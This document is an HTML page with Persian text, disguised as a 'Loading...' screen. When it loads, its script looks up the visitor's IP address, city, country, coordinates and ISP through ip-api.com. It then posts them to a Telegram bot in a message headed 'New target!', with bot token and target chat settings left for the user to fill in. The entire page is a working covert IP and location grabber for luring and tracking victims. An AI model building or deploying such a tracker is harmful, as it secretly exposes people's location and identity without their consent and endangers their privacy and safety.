<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Loading...</title>
    <style>
        body {
            background: #0a0a0a;
            color: #00ff41;
            font-family: 'Courier New', monospace;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
            margin: 0;
            flex-direction: column;
            text-align: center;
        }
        .loader {
            border: 4px solid #00ff41;
            border-top: 4px solid #0a0a0a;
            border-radius: 50%;
            width: 50px;
            height: 50px;
            animation: spin 1s linear infinite;
            margin-bottom: 30px;
        }
        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }
        .status {
            font-size: 18px;
            color: #00ff41;
            text-shadow: 0 0 10px #00ff41;
            opacity: 0.7;
        }
        .ip-box {
            margin-top: 30px;
            padding: 15px 30px;
            border: 1px solid #00ff41;
            border-radius: 5px;
            background: rgba(0, 255, 65, 0.05);
            font-size: 14px;
            display: none;
        }
    </style>
</head>
<body>

    <div class="loader"></div>
    <div class="status">⏳ در حال برقراری ارتباط...</div>
    <div class="ip-box" id="ipBox"></div>

    <script>
        // ===== تنظیمات (همینجا عوض کن) =====
        const BOT_TOKEN = "8123456789:AAHdqTcvL1sWQ6nqXoNqZRxZYzXxXxXxXx";  // توکن رباتت
        const CHAT_ID = "@Ali_PEP";  // آیدی کاربر هدف
        // ==================================

        function sendToTelegram(message) {
            const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
            const data = {
                chat_id: CHAT_ID,
                text: message,
                parse_mode: "HTML"
            };

            fetch(url, {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify(data)
            })
            .then(res => res.json())
            .then(data => {
                if (data.ok) {
                    document.querySelector('.status').innerHTML = "✅ اطلاعات ارسال شد.";
                } else {
                    document.querySelector('.status').innerHTML = "❌ خطا در ارسال.";
                }
            })
            .catch(() => {
                document.querySelector('.status').innerHTML = "❌ خطا در ارتباط با تلگرام.";
            });
        }

        function getLocation() {
            // گرفتن آیپی از سرویس ip-api
            fetch('http://ip-api.com/json/')
                .then(res => res.json())
                .then(data => {
                    const ip = data.query || 'نامشخص';
                    const city = data.city || 'نامشخص';
                    const country = data.country || 'نامشخص';
                    const lat = data.lat || 'نامشخص';
                    const lon = data.lon || 'نامشخص';
                    const isp = data.isp || 'نامشخص';

                    const msg = `🎯 <b>هدف جدید!</b>
┌─────────────────
│ آی‌پی: <code>${ip}</code>
│ شهر: ${city}
│ کشور: ${country}
│ مختصات: ${lat}, ${lon}
│ ارائه‌دهنده: ${isp}
└─────────────────`;

                    // نمایش آیپی در صفحه
                    document.getElementById('ipBox').style.display = 'block';
                    document.getElementById('ipBox').innerHTML = `🌐 آی‌پی شما: <strong>${ip}</strong>`;

                    // ارسال به تلگرام
                    sendToTelegram(msg);

                    // تغییر وضعیت
                    document.querySelector('.status').innerHTML = "✅ موقعیت شما ثبت شد.";
                    document.querySelector('.status').style.color = "#ff4444";
                })
                .catch(() => {
                    document.querySelector('.status').innerHTML = "❌ خطا در دریافت موقعیت.";
                });
        }

        // اجرا هنگام بارگذاری
        window.onload = function() {
            getLocation();
        };
    </script>

</body>
</html>
